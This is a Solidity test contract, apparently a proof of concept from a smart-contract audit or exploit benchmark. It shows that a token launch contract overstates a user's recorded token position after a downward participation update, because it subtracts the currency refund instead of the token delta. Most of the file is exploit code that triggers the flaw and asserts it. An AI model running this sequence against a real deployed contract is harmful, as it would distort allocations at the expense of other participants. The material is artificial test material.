// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_39_L00_r4 is ExhibitHarness {
    bytes32 private gid;
    bytes32 private uid;
    address private attacker;

    function exploit() internal override {
        attacker = user1;
        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(currency));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        gid = keccak256("exploit-group");
        uid = keccak256("exploit-user");

        _createGroup();
        _participate();
        _update();

        // Invariant: userTokens must equal the sum of active participation tokenAmounts.
        // After the downward update the user actually holds 1000e18 tokens (newInfo.tokenAmount),
        // but the recorded position is overstated at 1500e18 because the contract subtracted
        // refundCurrencyAmount (500e18) instead of the token delta (1000e18).
        uint256 pos = launch.getUserTokensByLaunchGroup(gid, uid);
        uint256 actual = launch.getParticipationInfo(keccak256("p2")).tokenAmount;
        assertEq(actual, 1000e18, "actual token amount");
        assertEq(pos, 1500e18, "overstated token position");
        assertTrue(pos != actual, "invariant broken: recorded position != actual tokens");

        // Record the broken accounting invariant as the measured impact.
        _impact("broken_invariant", 1);
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 5e17, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000e18,
            minTokenAmountPerUser: 500e18,
            maxTokenAmountPerUser: 3000e18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(gid, address(currency), cfg, settings);
        vm.stopPrank();
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: keccak256("p1"),
            userId: uid,
            userAddress: attacker,
            tokenAmount: 2000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(gid, address(currency), req.tokenAmount);
        vm.startPrank(attacker);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            prevLaunchParticipationId: keccak256("p1"),
            newLaunchParticipationId: keccak256("p2"),
            userId: uid,
            userAddress: attacker,
            tokenAmount: 1000e18,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
